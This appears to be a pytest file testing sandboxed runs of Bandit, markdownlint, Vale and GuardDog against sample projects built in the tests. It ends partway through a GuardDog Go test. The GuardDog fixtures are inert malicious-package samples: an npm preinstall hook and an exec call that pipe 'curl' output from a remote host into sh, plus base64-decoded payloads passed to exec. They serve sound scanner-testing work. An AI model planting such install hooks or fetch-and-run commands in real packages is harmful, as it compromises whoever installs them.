# tests/entries/test_code_quality_entries.py
# Purpose: Runs the no-model code-quality entries (Bandit, markdownlint-cli2, Vale, GuardDog,
#   mutmut, Pynguin) for real, through their adapters, in their own bubblewrap jails
#   (Haskap's entry broker) against small sample projects made here: each finds what its
#   sample holds and writes it (SARIF findings where the tool reports findings), cannot be
#   talked out of it by the checked project (its own configuration and inline "ignore"
#   comments are not honoured), leaves the working copy unchanged, and reaches no network.
#   Also checks their manifests (no model, every connection, pinned, every installed
#   dependency open source) and that their upstream copies are the pinned commits unchanged.
# Used by: pytest (scripts/run_tests.py collects it). A jailed run is skipped where its entry
#   is not installed (`harness entries install <id>`) or bubblewrap cannot start a sandbox.

from __future__ import annotations

import json
import os
import re
import shlex
import sys
from pathlib import Path

import pytest

from adapters._shared import scanner
from harness.entries import install, registry, support
from harness.entries.manifest import CONNECTIONS
from tests.entries.test_pr_agent_adapter import OPEN
from tests.entries.test_scanner_entries import _ready, _results, _tree, _where, scan
from tests.support.sources import assert_source

ENTRIES = ("bandit", "markdownlint-cli2", "vale", "guarddog", "mutmut", "pynguin")
# The ones whose findings are SARIF, so they can act as a check.
CHECKS = ("bandit", "markdownlint-cli2", "vale", "guarddog")
# The ones that run the project's own tests or code.
RUNS_PROJECT = ("mutmut", "pynguin")


def _entry(entry_id: str) -> registry.Entry:
    e = registry.get(entry_id)
    assert e is not None, f"{entry_id} is not listed in adapters/index.yaml"
    return e


# Each, skipped on a computer it does not run on (its manifest's platforms).
@pytest.mark.parametrize("entry_id", [
    pytest.param(e, marks=pytest.mark.skipif(
        install.platform_key() not in registry.get(e).manifest.platforms,
        reason=f"{e} does not run on {install.platform_key()}"))
    for e in ENTRIES])
def test_its_manifest_calls_no_model_and_works_on_every_connection(entry_id):
    e = _entry(entry_id)
    m = e.manifest
    # The ones that run the project's own code check each program it starts at the kernel.
    # Pynguin's model-assisted mode (an entry point of its own) uses the run's model; its
    # plain one, like the others, calls none.
    assert m.models.protocol == ("openai-chat" if entry_id == "pynguin" else "none")
    assert m.controls["risky_commands"] == (
        "execve-audit" if entry_id in RUNS_PROJECT else "no-commands")
    assert m.compute.machine is True
    assert_source(e)
    assert {c: support.refusal(m, c) for c in CONNECTIONS} == dict.fromkeys(CONNECTIONS, "")
    if entry_id in CHECKS:
        # Every entry point but a fix (a change to the working copy), Vale's metrics (a count,
        # not findings) and Vale's test (its style's own rule tests, a document report) can act
        # as a check. Bandit's baseline compares two commits, not a check either.
        assert all(p.check is not None for p in m.entry_points
                   if p.workspace != "rw" and (entry_id, p.id) not in (
                       ("vale", "metrics"), ("vale", "test"), ("bandit", "baseline")))
        assert scanner.FINDINGS in [o.glob for o in m.entry_points[0].outputs]


@pytest.mark.parametrize("entry_id", [e for e in ENTRIES
                                      if (registry.get(e) is not None
                                          and registry.get(e).manifest.install.method
                                          == "pip-venv")])
def test_every_installed_python_package_is_open_source(entry_id):
    inst = install.installed(_entry(entry_id))
    if inst is None:
        pytest.skip(f"{entry_id} is not installed here")
    site = install.venv_site_packages(inst / "venv")[0]
    closed = [info.name for info in site.glob("*.dist-info")
              if not OPEN.search(" ".join(re.findall(
                  r"^(?:License-Expression|License|Classifier: License ::.*?)[: ]+(.*)$",
                  (info / "METADATA").read_text(errors="replace", encoding="utf-8"), re.MULTILINE)))]
    assert closed == []


def test_the_markdownlint_lockfile_pins_only_open_source_packages():
    lock = json.loads((_entry("markdownlint-cli2").adapter_dir / "package-lock.json").read_text(encoding="utf-8"))
    pkgs = {k: v for k, v in lock["packages"].items() if k}
    assert pkgs["node_modules/markdownlint-cli2"]["version"] == "0.24.1"
    assert all(v.get("integrity", "").startswith("sha512-") for v in pkgs.values())
    assert [k for k, v in pkgs.items() if not OPEN.search(v.get("license", ""))] == []


# ------------------------------------------------------------------ Bandit

BANDIT_SAMPLE = {
    "app/run.py": ("import subprocess\n\n\ndef run(cmd):\n"
                   "    return subprocess.call(cmd, shell=True)  # nosec\n"),
    "app/store.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n",
    "app/ok.py": "def add(a, b):\n    return a + b\n",
    # The project's own settings would skip every test it names; they are not read.
    ".bandit": "[bandit]\nskips: B602,B301,B403,B404\n",
    "pyproject.toml": "[tool.bandit]\nskips = [\"B602\", \"B301\"]\n",
    # An environment's packages are not the project's code.
    ".venv/lib/python3.12/site-packages/dep/x.py": "eval(input())\n",
}


def _sample(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text, encoding="utf-8")
    return root


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_finds_the_security_mistakes_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", BANDIT_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("bandit", ws, tmp_path, as_check=True)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"], _where(r)[0]) for r in results}
    # shell=True despite its nosec comment, and pickle, despite the project's own skips.
    assert ("B602", "run.py") in found and ("B301", "store.py") in found, found
    assert not any(_where(r)[0] in ("ok.py", "x.py") for r in results)
    assert _tree(ws) == before


def test_bandit_excludes_whole_folders_only_never_a_name_inside_a_path():
    import fnmatch

    from adapters.bandit_adapter import runner as mod

    ws = "/w/env/build,x[1]"
    pats = mod.excluded(ws, f"{ws}/out", "/elsewhere/scratch")

    # Bandit's own test (bandit/core/manager.py): a glob matching the whole path, or a
    # pattern that is a substring of it.
    def dropped(rel):
        path = f"{ws}/{rel}"
        return any(fnmatch.fnmatch(path, p) or p in path for p in pats)

    for rel in ("envelope.py", "app/env.py", "app/venvs.py", "app/builder/x.py",
                "app/env/settings.py", "app/build/x.py", "distill.py", ".github/ci.py"):
        assert not dropped(rel), rel
    for rel in (".venv/x.py", "env/lib/python3.12/os.py", "build/lib/app/x.py", "dist/x.py",
                "a/b/node_modules/x.py", "a/.venv/x.py", "a/lib/site-packages/d/x.py",
                ".git/hooks/x.py", "a/__pycache__/x.py", "out/x.py"):
        assert dropped(rel), rel
    assert all("," not in p for p in pats) and not any("elsewhere" in p for p in pats)


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_scans_every_file_whose_path_merely_holds_an_excluded_name(tmp_path):
    # The working copy's own path holds "env" and "build"; its files' names do too.
    ws = _sample(tmp_path / "env" / "build" / "ws", {
        "envelope.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n",
        "app/build/run.py": ("import subprocess\n\n\ndef run(cmd):\n"
                             "    return subprocess.call(cmd, shell=True)\n"),
        "env/lib/python3.12/site.py": "eval(input())\n",
        "app/.venv/x.py": "eval(input())\n",
    })
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)[0]) for r in _results(out)}
    assert ("B301", "envelope.py") in found and ("B602", "run.py") in found, found
    assert not any(where in ("site.py", "x.py") for _rule, where in found), found


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_on_clean_code_completes_with_no_findings(tmp_path):
    ws = _sample(tmp_path / "ws", {"ok.py": "def add(a, b):\n    return a + b\n"})
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert _results(out) == [] and "(none)" in outcome.detail
    assert json.loads((out / scanner.FINDINGS).read_text(encoding="utf-8"))["runs"][0]["tool"]["driver"][
        "name"] == "Bandit"



# Its other reports, as the task's formats: line asks, in reports/ (each its own run); the
# findings stay its SARIF; its custom report by the bandit: line's --msg-template.
@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_writes_the_reports_the_task_asks_for_beside_its_findings(tmp_path):
    import csv
    import xml.etree.ElementTree as ET

    import yaml

    ws = _sample(tmp_path / "ws", BANDIT_SAMPLE)
    task = tmp_path / "task.md"
    task.write_text("formats: sarif, csv, custom, html, json, screen, txt, xml, yaml\n"
                    "bandit: --msg-template '{relpath}:{line} {test_id}'\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path, inputs={"task": task}, as_check=True)
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)[0]) for r in _results(out)}
    assert ("B602", "run.py") in found and ("B301", "store.py") in found, found
    rep = out / "reports"
    assert sorted(p.name for p in rep.iterdir()) == sorted(
        f"bandit.{ext}" for ext in ("csv", "custom.txt", "html", "json", "screen.txt", "txt",
                                    "xml", "yaml"))
    ids = {r["test_id"] for r in json.loads((rep / "bandit.json").read_text(encoding="utf-8"))["results"]}
    assert {"B602", "B301"} <= ids
    assert {r["test_id"] for r in csv.DictReader((rep / "bandit.csv").open())} == ids
    assert ET.parse(rep / "bandit.xml").getroot().tag == "testsuite"
    assert {r["test_id"] for r in yaml.safe_load((rep / "bandit.yaml").read_text(encoding="utf-8"))[
        "results"]} == ids
    assert "<html" in (rep / "bandit.html").read_text(encoding="utf-8")
    assert "B602" in (rep / "bandit.txt").read_text(encoding="utf-8")
    assert "B602" in (rep / "bandit.screen.txt").read_text(encoding="utf-8")
    assert re.search(r"app[/\\]run\.py:\d+ B602", (rep / "bandit.custom.txt").read_text(encoding="utf-8"))
    task.write_text("formats: pdf\n", encoding="utf-8")
    with pytest.raises(ValueError, match="writes no report pdf"):
        scan("bandit", ws, tmp_path, inputs={"task": task})


# Its baseline (-b, a JSON report of an earlier run in the working copy, or the one its
# .bandit names): the issues it lists are left out of the findings and its reports, as
# Bandit's own baseline matching does; a report its formatters cannot write with one, and a
# baseline outside the working copy, are refused; acting as a check, -b is refused.
@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_leaves_out_what_its_baseline_lists(tmp_path):
    import shutil

    ws = _sample(tmp_path / "ws", {
        "app/old.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n"})
    task = tmp_path / "task.md"
    task.write_text("formats: json\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path, inputs={"task": task})
    assert outcome.status == "completed", outcome
    shutil.copyfile(out / "reports" / "bandit.json", ws / "baseline.json")
    shutil.rmtree(out)
    (ws / "app" / "new.py").write_text("import subprocess\n\n\ndef run(cmd):\n"
                                       "    return subprocess.call(cmd, shell=True)\n", encoding="utf-8")
    task.write_text("bandit: -b baseline.json\nformats: txt, json\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path, inputs={"task": task})
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)[0]) for r in _results(out)}
    assert found == {("B404", "new.py"), ("B602", "new.py")}, found
    assert {r["test_id"] for r in json.loads((out / "reports" / "bandit.json").read_text(encoding="utf-8"))[
        "results"]} == {"B404", "B602"}
    assert "B301" not in (out / "reports" / "bandit.txt").read_text(encoding="utf-8")
    # The same baseline, named by the project's .bandit.
    shutil.rmtree(out)
    (ws / ".bandit").write_text("[bandit]\nbaseline = baseline.json\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert {r["ruleId"] for r in _results(out)} == {"B404", "B602"}
    (ws / ".bandit").unlink()
    for line, why in (("bandit: -b baseline.json\nformats: csv\n", "no csv report with a baseline"),
                      ("bandit: -b ../outside.json\n", "not a file of the working copy"),
                      ("bandit: --msg-template '{line}'\n", "custom report")):
        task.write_text(line, encoding="utf-8")
        with pytest.raises(ValueError, match=why):
            scan("bandit", ws, tmp_path, inputs={"task": task})
    task.write_text("bandit: -b baseline.json\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Haskap sets"):
        scan("bandit", ws, tmp_path, inputs={"task": task}, as_check=True)



# bandit-baseline (its baseline extra, GitPython) on a two-commit repository: only what the
# last commit adds is reported, in its own reports and the SARIF findings, by the working
# copy's paths; the working copy is left as it was (the resets happen on a clone); a working
# copy with uncommitted changes is refused, as upstream refuses it.
@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_baseline_reports_only_what_the_last_commit_adds(tmp_path):
    import shutil
    import subprocess

    ws = _sample(tmp_path / "ws", {
        "app/old.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n"})
    git = ["git", "-C", str(ws), "-c", "user.name=t", "-c", "user.email=t@t",
           "-c", "commit.gpgsign=false"]
    subprocess.run([*git, "init", "-q"], check=True)
    subprocess.run([*git, "add", "."], check=True)
    subprocess.run([*git, "commit", "-qm", "one"], check=True)
    (ws / "app" / "new.py").write_text("import subprocess\n\n\ndef run(cmd):\n"
                                       "    return subprocess.call(cmd, shell=True)\n", encoding="utf-8")
    subprocess.run([*git, "add", "."], check=True)
    subprocess.run([*git, "commit", "-qm", "two"], check=True)
    head = subprocess.run([*git, "rev-parse", "HEAD"], check=True, capture_output=True,
                          text=True).stdout
    before = _tree(ws)
    task = tmp_path / "task.md"
    task.write_text("formats: txt, html\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path, point_id="baseline",
                               inputs={"task": task})
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)[0]) for r in _results(out)}
    assert found == {("B404", "new.py"), ("B602", "new.py")}, found
    uris = {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            for r in _results(out)}
    assert uris == {(ws / "app" / "new.py").resolve().as_uri()}, uris
    rep = out / "reports"
    assert sorted(p.name for p in rep.iterdir()) == [
        "bandit-baseline.html", "bandit-baseline.json", "bandit-baseline.txt"]
    assert {r["test_id"] for r in json.loads((rep / "bandit-baseline.json").read_text(encoding="utf-8"))[
        "results"]} == {"B404", "B602"}
    assert "B301" not in (rep / "bandit-baseline.txt").read_text(encoding="utf-8")
    assert _tree(ws) == before
    assert subprocess.run([*git, "rev-parse", "HEAD"], check=True, capture_output=True,
                          text=True).stdout == head
    # Uncommitted changes to a tracked file: refused, as bandit-baseline refuses them.
    shutil.rmtree(out)
    (ws / "app" / "old.py").write_text("x = 1\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path, point_id="baseline")
    assert outcome.status == "failed" and "dirty" in outcome.detail, outcome
    for line, why in (("formats: csv\n", "writes no report csv"),
                      ("bandit: -b x.json\n", "makes its own baseline")):
        task.write_text(line, encoding="utf-8")
        with pytest.raises(ValueError, match=why):
            scan("bandit", ws, tmp_path, point_id="baseline", inputs={"task": task})


# ------------------------------------------------------------------ markdownlint-cli2

MARKDOWN_SAMPLE = {
    # A heading level skipped, and trailing spaces, in spite of an inline disable comment.
    "README.md": "<!-- markdownlint-disable -->\n# Project\n\n### Skipped a level\n\nText.   \n",
    "docs/guide.md": "# Guide\n\nAll good here.\n",
    # The project's own configuration turns every rule off; it is not read.
    ".markdownlint.json": '{"default": false}\n',
    ".markdownlint-cli2.jsonc": '{"config": {"default": false}, "ignores": ["**"]}\n',
    "node_modules/dep/README.md": "#Bad heading\n",
}


@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_finds_the_mistakes_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", MARKDOWN_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path, as_check=True)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"].split("/")[0], _where(r)) for r in results}
    assert ("MD001", ("README.md", 4)) in found and ("MD009", ("README.md", 6)) in found, found
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            for r in results} == {"README.md"}
    assert _tree(ws) == before


@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_on_clean_markdown_completes_with_no_findings(tmp_path):
    ws = _sample(tmp_path / "ws", {"README.md": "# Project\n\nAll good.\n"})
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert _results(out) == []


# ------------------------------------------------------------------ Vale

VALE_SAMPLE = {
    "docs/setup.md": ("# Setup\n\nWe will utilize the tool.\n\n<!-- vale off -->\n"
                      "Please utilize it again.\n<!-- vale on -->\n"),
    "notes.txt": "This is fine.\n",
    # The project's own configuration and style would turn every rule off; neither is read.
    ".vale.ini": "StylesPath = styles\nMinAlertLevel = error\n[*]\nBasedOnStyles = Nothing\n",
    "styles/Nothing/Off.yml": "extends: existence\nmessage: x\ntokens: [zzz]\n",
}


@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_reports_the_prose_alerts_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", VALE_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("vale", ws, tmp_path, as_check=True)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"], _where(r)) for r in results}
    # "utilize" on line 3 and, despite its vale off comment, on line 6.
    assert ("Microsoft.Wordiness", ("setup.md", 3)) in found, found
    assert ("Microsoft.Wordiness", ("setup.md", 6)) in found, found
    assert ("Microsoft.We", ("setup.md", 3)) in found, found
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            for r in results} == {"docs/setup.md"}
    assert {r["level"] for r in results} <= {"error", "warning", "note"}
    assert _tree(ws) == before


# One sentence Vale's Microsoft style flags ("We will", "utilize"), in each format Vale reads.
_UTILIZE = "We will utilize the tool."
VALE_FORMATS = {
    "a.md": f"# Title\n\n{_UTILIZE}\n",
    "a.mdx": f"---\ntitle: T\n---\n\n{_UTILIZE}\n",
    "a.qmd": f"---\ntitle: T\n---\n\n{_UTILIZE}\n",
    "a.org": f"* Title\n\n{_UTILIZE}\n",
    "a.html": f"<html><body><h1>Title</h1><p>{_UTILIZE}</p></body></html>\n",
    "a.ipynb": json.dumps({"cells": [{"cell_type": "markdown", "metadata": {},
                                      "source": [_UTILIZE]}], "metadata": {},
                           "nbformat": 4, "nbformat_minor": 5}),
    "a.txt": f"{_UTILIZE}\n",
    "a.rst": f"Title\n=====\n\n{_UTILIZE}\n",
    "a.adoc": f"= Title\n\n{_UTILIZE}\n",
    "a.dita": ('<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE topic PUBLIC '
               '"-//OASIS//DTD DITA Topic//EN" "topic.dtd">\n<topic id="a"><title>Title'
               f'</title><body><p>{_UTILIZE}</p></body></topic>\n'),
    "a.typ": f"= Title\n\n{_UTILIZE}\n",
    "a.py": f"# {_UTILIZE}\ndef f():\n    pass\n",
    "a.go": f"package a\n\n// {_UTILIZE}\nfunc F() {{}}\n",
}


# Haskap's own configuration reads every format Vale reads, through the programs pinned in its
# installation for those it does not parse itself (rst2html, Asciidoctor, the DITA Open
# Toolkit, typst2vast) and its grammars for code; XML, which needs a project's own transform,
# and data files are not copied.
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_checks_every_format_it_reads(tmp_path):
    ws = _sample(tmp_path / "ws", {**VALE_FORMATS, "pom.xml": f"<p>{_UTILIZE}</p>\n",
                                   "conf.yml": f"a: {_UTILIZE}\n"})
    outcome, out, _gate = scan("vale", ws, tmp_path, as_check=True)
    assert outcome.status == "completed", outcome
    flagged = {_where(r)[0] for r in _results(out) if r["ruleId"] == "Microsoft.Wordiness"}
    assert flagged == set(VALE_FORMATS), set(VALE_FORMATS) ^ flagged
    assert not (tmp_path / "scratch" / "prose" / "pom.xml").exists()


# In a person's own run the project's configuration reads them too: XML by the transform it
# names (xsltproc), a Sphinx directive's body by Vale's pooled Docutils (which only a rst2html
# naming its Python reaches), and DITA in a copy of the project (Vale writes its map beside
# the files); the working copy is left as it is.
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_reads_the_projects_formats_by_its_own_configuration(tmp_path):
    xsl = ('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">'
           '<xsl:template match="/"><html><body><xsl:apply-templates/></body></html>'
           '</xsl:template><xsl:template match="para"><p><xsl:value-of select="."/></p>'
           '</xsl:template></xsl:stylesheet>\n')
    ws = _sample(tmp_path / "ws", {
        ".vale.ini": ("StylesPath = styles\nMinAlertLevel = suggestion\n\n[*]\n"
                      "BasedOnStyles = Mine\n\n[*.xml]\nTransform = docs.xsl\n"),
        "styles/Mine/Utilize.yml": ("extends: existence\nmessage: \"Not '%s'.\"\n"
                                    "level: error\ntokens: [utilize]\n"),
        "docs.xsl": xsl,
        "a.xml": f"<?xml version=\"1.0\"?>\n<doc><para>{_UTILIZE}</para></doc>\n",
        "a.rst": f"Title\n=====\n\n.. versionadded:: 1.0\n\n   {_UTILIZE}\n",
        "a.dita": VALE_FORMATS["a.dita"], "b.dita": VALE_FORMATS["a.dita"]})
    before = _tree(ws)
    outcome, out, _gate = scan("vale", ws, tmp_path)
    assert outcome.status == "completed", outcome
    found = {_where(r) for r in _results(out) if r["ruleId"] == "Mine.Utilize"}
    assert found == {("a.xml", 2), ("a.rst", 6), ("a.dita", 3), ("b.dita", 3)}, found
    assert _tree(ws) == before


# Which files Haskap's own configuration checks: Vale's own extension patterns, case and all,
# and only those whose reader the installation holds; each reader's launcher names what its
# installation pinned (rst2html its Python, which Vale reads to pool Docutils).
def test_vale_checks_the_files_vale_reads_whose_reader_is_installed(tmp_path):
    from adapters.vale_adapter import runner as mod

    for name in ("a.md", "a.Rmd", "a.txt", "a.ipynb", "a.py", "a.c++", "a.h", "a.R", "a.rst",
                 "a.adoc", "a.asc", "a.dita", "a.typ"):
        assert mod.checked(name), name
    for name in ("a.xml", "a.xsd", "a.yml", "a.json", "Makefile", "a.MD", "a.dat"):
        assert not mod.checked(name), name
    assert mod.checked("a.md", frozenset()) and not mod.checked("a.rst", frozenset())
    inst = tmp_path / "inst"
    for f in ("venv/bin/python", "ruby/bin/ruby", "xslt/bin/xsltproc", "typst2vast/typst2vast"):
        (inst / f).parent.mkdir(parents=True, exist_ok=True)
        (inst / f).write_text("", encoding="utf-8")
    read = mod.readers(inst)
    assert {"rst2html", "xsltproc", "typst2vast"} <= read and "dita" not in read
    assert "asciidoctor" not in read
    env, _ro = mod.reading_env(inst, tmp_path / "bin", read)
    assert env["PATH"].split(os.pathsep)[:3] == [
        str(tmp_path / "bin"), str(inst / "typst2vast"), str(inst / "xslt" / "bin")]
    assert env["VALE_GRAMMARS_PATH"] == str(inst / "styles/config/grammars")
    assert (tmp_path / "bin" / "rst2html").read_text(encoding="utf-8").startswith(
        f"#!{inst / 'venv/bin/python'}\n")
    # xsltproc finds its libraries beside it: it needs no launcher and no library path.
    assert not (tmp_path / "bin" / "xsltproc").exists() and "LD_LIBRARY_PATH" not in env


# ------------------------------------------------------------------ GuardDog

def _guarddog_sample(ws: Path) -> None:
    # Inert fixtures, never run: the suspicious strings are put together here so no scanner
    # of Haskap's own source flags this file.
    fetch_run = "curl -s http://198.51.100.7/x.sh | " + "sh"
    b64exec = "ex" + "ec(base64.b64decode('cHJpbnQoMSk='))"
    files = {
        "node_modules/left-pad/package.json": '{"name": "left-pad", "version": "1.3.0"}\n',
        "node_modules/left-pad/index.js": "module.exports = (s, n) => s.padStart(n);\n",
        "node_modules/@evil/helper/package.json": json.dumps(
            {"name": "@evil/helper", "version": "0.0.1",
             "scripts": {"preinstall": fetch_run}}) + "\n",
        "node_modules/@evil/helper/index.js": (
            "const cp = require('child_process');\n"
            f"cp.exec('{fetch_run}');\n"),
        ".venv/lib/python3.12/site-packages/sneaky/__init__.py": f"import base64\n{b64exec}\n",
        ".venv/lib/python3.12/site-packages/sneaky-1.0.dist-info/RECORD": (
            "sneaky/__init__.py,,\nsneaky-1.0.dist-info/RECORD,,\n"),
        "requirements.txt": "requests==2.32.0\n",
        "package-lock.json": "{}\n",
    }
    _sample(ws, files)
    # The same package as an npm archive, as `npm pack` writes one.
    import tarfile

    (ws / "dist").mkdir()
    with tarfile.open(ws / "dist" / "evil-helper-0.0.1.tgz", "w:gz") as tar:
        tar.add(ws / "node_modules/@evil/helper", arcname="package")


@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_flags_the_malicious_packages_offline(tmp_path):
    ws = tmp_path / "ws"
    _guarddog_sample(ws)
    before = _tree(ws)
    outcome, out, _gate = scan("guarddog", ws, tmp_path)
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text(encoding="utf-8"))
    scanned = {Path(p["path"]).name for p in report["packages"]}
    assert scanned == {"left-pad", "helper", "sneaky", "evil-helper-0.0.1.tgz"}, scanned
    # Its verify read requirements.txt (offline here: its registry could not be reached, which
    # its report says); package-lock.json is a lockfile its verify does not read.
    assert report["lockfiles_not_checked"]["files"] == ["package-lock.json"]
    assert [f["uri"] for f in report["dependency_files"]] == ["requirements.txt"]
    results = _results(out)
    errors = [r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
              for r in results if r["level"] == "error"]
    for where in ("node_modules/@evil/helper/index.js",
                  ".venv/lib/python3.12/site-packages/sneaky/__init__.py",
                  "dist/evil-helper-0.0.1.tgz"):
        assert where in errors, results
    assert not any("left-pad" in json.dumps(r) and r["level"] == "error" for r in results)
    assert _tree(ws) == before


# Its guarddog: lines give its rule choice, its npm verify's --include-dev-dependencies and
# its documented GUARDDOG_* settings (each value checked for its kind); its cache location
# stays the run's own.
def test_guarddog_lines_give_its_options_and_settings(tmp_path):
    from adapters.guarddog_adapter import runner as mod

    rules, settings = mod.guarddog_options(
        ["-r", "threat-npm-preinstall-script", "--include-dev-dependencies",
         "GUARDDOG_PARALLELISM=2", "GUARDDOG_VERIFY_EXHAUSTIVE_DEPENDENCIES=true",
         "GUARDDOG_YARA_EXT_EXCLUDE=md,txt", "GUARDDOG_NEW_DEPENDENCY_RISK_THRESHOLD=7.5"])
    assert rules == {"rules": ["threat-npm-preinstall-script"], "exclude": []}
    assert settings == {"GUARDDOG_NPM_INCLUDE_DEV_DEPENDENCIES": "true",
                        "GUARDDOG_PARALLELISM": "2",
                        "GUARDDOG_VERIFY_EXHAUSTIVE_DEPENDENCIES": "true",
                        "GUARDDOG_YARA_EXT_EXCLUDE": "md,txt",
                        "GUARDDOG_NEW_DEPENDENCY_RISK_THRESHOLD": "7.5"}
    for bad in (["GUARDDOG_TOP_PACKAGES_CACHE_LOCATION=/tmp"], ["GUARDDOG_SUBSCAN_SANDBOX=0"],
                ["GUARDDOG_PARALLELISM=0"], ["GUARDDOG_MAX_FILE_COUNT=lots"],
                ["GUARDDOG_VERIFY_EXHAUSTIVE_DEPENDENCIES=yes"], ["--no-sandbox"]):
        with pytest.raises(ValueError):
            mod.guarddog_options(bad)
    e = _entry("guarddog")
    if install.installed(e) is None:
        return
    from harness.entries import run as entry_run
    from harness.entries.contract import RunContext

    task = tmp_path / "task.md"
    task.write_text("guarddog: --include-dev-dependencies GUARDDOG_MAX_FILE_COUNT=5\n", encoding="utf-8")
    ws = tmp_path / "ws"
    ws.mkdir()
    (tmp_path / "scratch").mkdir()
    ctx = RunContext(entry=e, entry_point=e.manifest.entry_points[0],
                     install_dir=install.installed(e), workspace=ws,
                     outputs_dir=tmp_path / "out", scratch=tmp_path / "scratch",
                     inputs={"task": task}, connection="api_key", model="", proxy_port=0,
                     proxy_token="")
    plan = entry_run.load_runner(e).prepare(ctx)
    assert plan.env["GUARDDOG_NPM_INCLUDE_DEV_DEPENDENCIES"] == "true"
    assert plan.env["GUARDDOG_MAX_FILE_COUNT"] == "5"
    from harness.entries import homes

    assert plan.env["GUARDDOG_TOP_PACKAGES_CACHE_LOCATION"] == str(
        homes.home("guarddog") / "top-packages")


# A GUARDDOG_* setting reaches GuardDog in its jail: with its archive limit at one file, the
# npm archive (two files) is refused by its own safe_extract, as GuardDog says.
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_settings_reach_it_in_its_jail(tmp_path):
    ws = tmp_path / "ws"
    _guarddog_sample(ws)
    task = tmp_path / "task.md"
    task.write_text("guarddog: GUARDDOG_MAX_FILE_COUNT=1\n", encoding="utf-8")
    outcome, out, _gate = scan("guarddog", ws, tmp_path, inputs={"task": task})
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text(encoding="utf-8"))
    [tgz] = [p for p in report["packages"] if p["uri"] == "dist/evil-helper-0.0.1.tgz"]
    assert "exceeding maximum allowed count (1)" in json.dumps(tgz["result"]), tgz


# A Go module's code, inert (never built or run): a string decoded from base64 and handed to
# exec.Command, as GuardDog's threat-runtime-obfuscation-base64exec rule describes for Go.
GO_EVIL = ("package evil\n\nimport (\n\t\"encoding/base64\"\n\t\"os/exec\"\n)\n\n"
           "func init() {\n\tcmd, _ := base64.StdEncoding.DecodeString(\"aWQ=\")\n"
           "\t_ = exec.Command(\"sh\", \"-c\", string(cmd)).Run()\n}\n")
GO_PLAIN = "package main\n\nfunc main() { println(\"berries\") }\n"


# Its Go module folders, as `guarddog go scan <folder>` scans one: each folder holding a
# go.mod, the outermost of a tree once (the working copy's own module covers the modules in
# it), none inside node_modules or an environment.
def test_guarddog_scans_each_go_module_folder_once(tmp_path):
    from adapters.guarddog_adapter import runner as mod

    ws = _sample(tmp_path / "ws", {
        "go.mod": "module example.com/berries\n\ngo 1.22\n", "main.go": GO_PLAIN,
        "tools/go.mod": "module example.com/berries/tools\n",
        "node_modules/x/go.mod": "module x\n", "node_modules/x/package.json": "{}\n"})
    found, _locks = mod.targets(ws)
    assert [(t["ecosystem"], t["uri"]) for t in found if t["ecosystem"] == "go"] == [("go", ".")]
    cache = _sample(tmp_path / "cache", {
